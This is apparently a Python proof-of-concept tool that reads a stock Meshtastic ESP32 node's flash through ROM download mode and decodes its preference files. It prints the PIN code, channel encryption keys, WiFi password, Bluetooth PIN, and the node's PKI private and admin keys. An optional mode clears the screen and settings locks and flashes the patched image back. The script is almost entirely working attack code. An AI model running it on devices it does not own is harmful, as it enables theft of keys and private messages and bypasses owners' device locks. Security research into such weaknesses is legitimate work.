#!/usr/bin/env python3
"""dump_prefs.py — PoC: physical-access read-out (and lock removal) of a stock
Meshtastic ESP32 node via ROM download mode.

Why this works: `config.security.serial_enabled = false` only disables the
APP's serial console (SerialConsole.cpp). The ROM bootloader is untouched, so
BOOT+RST (or the DTR/RTS auto-reset) always enters download mode, and esptool
reads raw flash. Prefs are protobuf files on the LittleFS partition
(/prefs/*.proto), unencrypted on stock builds.

What it dumps (field numbers from the vendored protobufs/):
  uiconfig.proto   -> screen_lock (4), settings_lock (5), pin_code (6)
  channels.proto   -> channel names + PSKs (resolving the 1-byte shorthand)
  config.proto     -> WiFi ssid/psk, BT fixed pin, serial_enabled, PKI
                      public/private/admin keys (SecurityConfig 9,
                      NetworkConfig 4, BluetoothConfig 7)

Usage:
  dump_prefs.py --port /dev/ttyACM0                 read the node, decode prefs
  dump_prefs.py --image fs.bin                      decode an existing dump
  dump_prefs.py --port /dev/ttyACM0 --unlock --flash
        clear screen_lock/settings_lock and flash the patched image back
        (destructive to the on-flash prefs only in the lock fields, but YOU
        are writing raw flash — a power cut mid-write bricks the partition)

Deps (PEP-668: use a venv):  pip install esptool littlefs-python
Bench prep: hold BOOT, tap RST (or let esptool's auto-reset do it). The node
reboots normally afterwards; nothing is written unless --flash is given.
"""
import argparse
import base64
import struct
import subprocess
import sys
import tempfile
from pathlib import Path

PTABLE_OFFSET = 0x8000
PTABLE_LEN = 0xC00
# ESP32 partition subtypes we treat as the prefs filesystem (Meshtastic mounts
# LittleFS on the "spiffs"-labelled data partition)
FS_SUBTYPES = {0x82: "spiffs", 0x83: "littlefs"}
BLOCK_SIZE = 4096

# The Meshtastic "1-byte shorthand" PSK base (channel.proto: psk=1 means this
# default key; 2..10 add 1..9 to the last byte; 0 disables crypto)
DEFAULT_PSK = bytes([0xD4, 0xF1, 0xBB, 0x3A, 0x20, 0x29, 0x07, 0x59,
                     0xF0, 0xBC, 0xFF, 0xAB, 0xCF, 0x4E, 0x69, 0x01])


# --- minimal protobuf wire reader (varint + length-delimited, all we need) ---
def pb_fields(data: bytes):
    """Yield (field_no, wire_type, value) — varint as int, LEN as bytes."""
    i, n = 0, len(data)
    while i < n:
        key, i = _varint(data, i)
        field, wt = key >> 3, key & 7
        if wt == 0:
            v, i = _varint(data, i)
        elif wt == 2:
            ln, i = _varint(data, i)
            v = data[i:i + ln]
            i += ln
        elif wt == 5:
            v = struct.unpack_from("<I", data, i)[0]; i += 4
        elif wt == 1:
            v = struct.unpack_from("<Q", data, i)[0]; i += 8
        else:
            raise ValueError(f"unsupported wire type {wt}")
        yield field, wt, v


def _varint(data: bytes, i: int):
    shift = out = 0
    while True:
        b = data[i]; i += 1
        out |= (b & 0x7F) << shift
        if not (b & 0x80):
            return out, i
        shift += 7


def pb_get(fields, no, default=None):
    for f, _wt, v in fields:
        if f == no:
            return v
    return default


def enc_varint(v: int) -> bytes:
    out = bytearray()
    while True:
        b = v & 0x7F
        v >>= 7
        out.append(b | 0x80 if v else b)
        if not v:
            return bytes(out)


def enc_bool_field(no: int, on: bool) -> bytes:
    return enc_varint(no << 3) + (b"\x01" if on else b"\x00")


# --- esptool wrappers --------------------------------------------------------
def esptool(port: str, *args) -> None:
    cmd = ["esptool.py", "--port", port, *args]
    print(f"$ {' '.join(cmd)}", file=sys.stderr)
    subprocess.run(cmd, check=True)


def find_fs_partition(pt: bytes):
    for off in range(0, len(pt) - 32, 32):
        e = pt[off:off + 32]
        if struct.unpack_from("<H", e, 0)[0] != 0x50AA:
            continue
        _type, subtype = e[2], e[3]
        poff, psize = struct.unpack_from("<II", e, 4)
        label = e[12:24].split(b"\0")[0].decode(errors="replace")
        if _type == 1 and subtype in FS_SUBTYPES:
            return label, poff, psize
    raise SystemExit("no spiffs/littlefs data partition found in the table")


def read_image(port: str) -> tuple[bytes, int]:
    with tempfile.TemporaryDirectory() as td:
        ptbin = Path(td) / "pt.bin"
        esptool(port, "read_flash", str(PTABLE_OFFSET), str(PTABLE_LEN), str(ptbin))
        label, off, size = find_fs_partition(ptbin.read_bytes())
        print(f"fs partition '{label}' @ {off:#x}, {size // 1024} KiB", file=sys.stderr)
        fsbin = Path(td) / "fs.bin"
        esptool(port, "read_flash", hex(off), str(size), str(fsbin))
        return fsbin.read_bytes(), off


# --- LittleFS ----------------------------------------------------------------
def mount_fs(image: bytes):
    import littlefs  # littlefs-python
    fs = littlefs.LittleFS(block_size=BLOCK_SIZE,
                           block_count=len(image) // BLOCK_SIZE)
    fs.context.buffer = bytearray(image)  # in-memory backend we can save back
    fs.mount()
    return fs


def read_pref(fs, name: str) -> bytes | None:
    path = f"/prefs/{name}"
    try:
        with fs.open(path, "rb") as f:
            return f.read()
    except Exception:
        return None


# --- decoders (hand-rolled per the vendored .proto field numbers) ------------
def show_uiconfig(data: bytes) -> None:
    f = list(pb_fields(data))
    print("uiconfig.proto (DeviceUIConfig):")
    print(f"  screen_lock   = {bool(pb_get(f, 4, 0))}")
    print(f"  settings_lock = {bool(pb_get(f, 5, 0))}")
    pin = pb_get(f, 6, 0)
    print(f"  pin_code      = {pin if pin else '(unset)'}")


def resolve_psk(psk: bytes) -> bytes | None:
    if len(psk) == 0 or (len(psk) == 1 and psk[0] == 0):
        return None  # crypto disabled
    if len(psk) == 1:
        k = bytearray(DEFAULT_PSK)
        k[-1] += psk[0] - 1
        return bytes(k)
    return psk


def show_channels(data: bytes) -> None:
    print("channels.proto (ChannelFile):")
    for f, _wt, ch in pb_fields(data):
        if f != 1:
            continue
        cf = list(pb_fields(ch))
        idx = pb_get(cf, 1, 0)
        settings = pb_get(cf, 2, b"")
        name, psk = "(unset)", b""
        if settings:
            sf = list(pb_fields(settings))
            psk = pb_get(sf, 2, b"")
            name = pb_get(sf, 3, b"").decode(errors="replace") or "(unnamed)"
        key = resolve_psk(psk)
        if key is None:
            print(f"  [{idx}] {name}: NO ENCRYPTION")
        else:
            short = " (1-byte shorthand -> default key)" if len(psk) == 1 else ""
            print(f"  [{idx}] {name}: psk = {base64.b64encode(key).decode()}{short}")


def show_config(data: bytes) -> None:
    print("config.proto (LocalConfig):")
    for f, _wt, sub in pb_fields(data):
        if f == 4:  # NetworkConfig
            nf = list(pb_fields(sub))
            ssid = pb_get(nf, 3, b"").decode(errors="replace")
            psk = pb_get(nf, 4, b"").decode(errors="replace")
            if ssid:
                print(f"  wifi: ssid={ssid!r} psk={psk!r}")
        elif f == 7:  # BluetoothConfig
            bf = list(pb_fields(sub))
            if pb_get(bf, 1, 0) and pb_get(bf, 2, 0) == 1:
                print(f"  bluetooth: fixed_pin = {pb_get(bf, 3, 0)}")
        elif f == 9:  # SecurityConfig
            sf = list(pb_fields(sub))
            print(f"  security: serial_enabled={bool(pb_get(sf, 5, 0))} "
                  f"is_managed={bool(pb_get(sf, 4, 0))}")
            priv = pb_get(sf, 2, b"")
            pub = pb_get(sf, 1, b"")
            if pub:
                print(f"  pki public_key  = {pub.hex()}")
            if priv:
                print(f"  pki PRIVATE key = {priv.hex()}  <-- the real prize: "
                      "signs/decrypts this node's PKI DMs")
            admins = [v for ff, _w, v in pb_fields(sub) if ff == 3]
            for i, k in enumerate(admins):
                print(f"  admin_key[{i}]    = {k.hex()}")


# --- unlock -------------------------------------------------------------------
def patch_uiconfig(data: bytes) -> bytes:
    """Re-encode DeviceUIConfig with both locks cleared (drops absent fields,
    keeps everything else verbatim)."""
    out = bytearray()
    have_locks = False
    for f, wt, v in pb_fields(data):
        if f in (4, 5):  # screen_lock / settings_lock
            have_locks = True
            continue
        if wt == 0:
            out += enc_varint(f << 3) + enc_varint(v)
        elif wt == 2:
            out += enc_varint(f << 3 | 2) + enc_varint(len(v)) + v
        elif wt == 5:
            out += enc_varint(f << 3 | 5) + struct.pack("<I", v)
        elif wt == 1:
            out += enc_varint(f << 3 | 1) + struct.pack("<Q", v)
    out += enc_bool_field(4, False) + enc_bool_field(5, False)
    if not have_locks:
        print("note: locks were not set in the first place", file=sys.stderr)
    return bytes(out)


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    src = ap.add_mutually_exclusive_group(required=True)
    src.add_argument("--port", help="serial port of a node in download mode")
    src.add_argument("--image", type=Path, help="existing LittleFS image dump")
    ap.add_argument("--unlock", action="store_true",
                    help="clear screen_lock/settings_lock in uiconfig.proto")
    ap.add_argument("--flash", action="store_true",
                    help="with --unlock --port: write the patched image back")
    args = ap.parse_args()

    fs_off = None
    if args.port:
        image, fs_off = read_image(args.port)
        dump = Path("fs_dump.bin")
        dump.write_bytes(image)
        print(f"raw fs image saved to {dump}", file=sys.stderr)
    else:
        image = args.image.read_bytes()

    fs = mount_fs(image)
    prefs = sorted(p for p in fs.listdir("/prefs")) if any(
        p == "prefs" for p in fs.listdir("/")) else []
    print(f"/prefs: {', '.join(prefs) if prefs else '(none found)'}\n")

    ui = read_pref(fs, "uiconfig.proto")
    ch = read_pref(fs, "channels.proto")
    cf = read_pref(fs, "config.proto")
    if ui:
        show_uiconfig(ui)
    if ch:
        show_channels(ch)
    if cf:
        show_config(cf)
    if not (ui or ch or cf):
        print("no prefs decoded — wrong partition? (dump looked empty)")

    if args.unlock:
        if not ui:
            sys.exit("no uiconfig.proto to patch")
        patched = patch_uiconfig(ui)
        with fs.open("/prefs/uiconfig.proto", "wb") as f:
            f.write(patched)
        fs.unmount()
        out = Path("fs_unlocked.bin")
        out.write_bytes(fs.context.buffer)
        print(f"\npatched image written to {out} (locks cleared)")
        # prove the patch survives a fresh mount (CRC-valid LittleFS commit)
        fs2 = mount_fs(bytes(fs.context.buffer))
        show_uiconfig(read_pref(fs2, "uiconfig.proto"))
        fs2.unmount()
        if args.flash:
            if fs_off is None:
                sys.exit("--flash needs --port (image mode has no offset)")
            print("writing patched image to flash…", file=sys.stderr)
            esptool(args.port, "write_flash", hex(fs_off), str(out))
            print("done — reboot the node; the screen lock is gone")


if __name__ == "__main__":
    main()
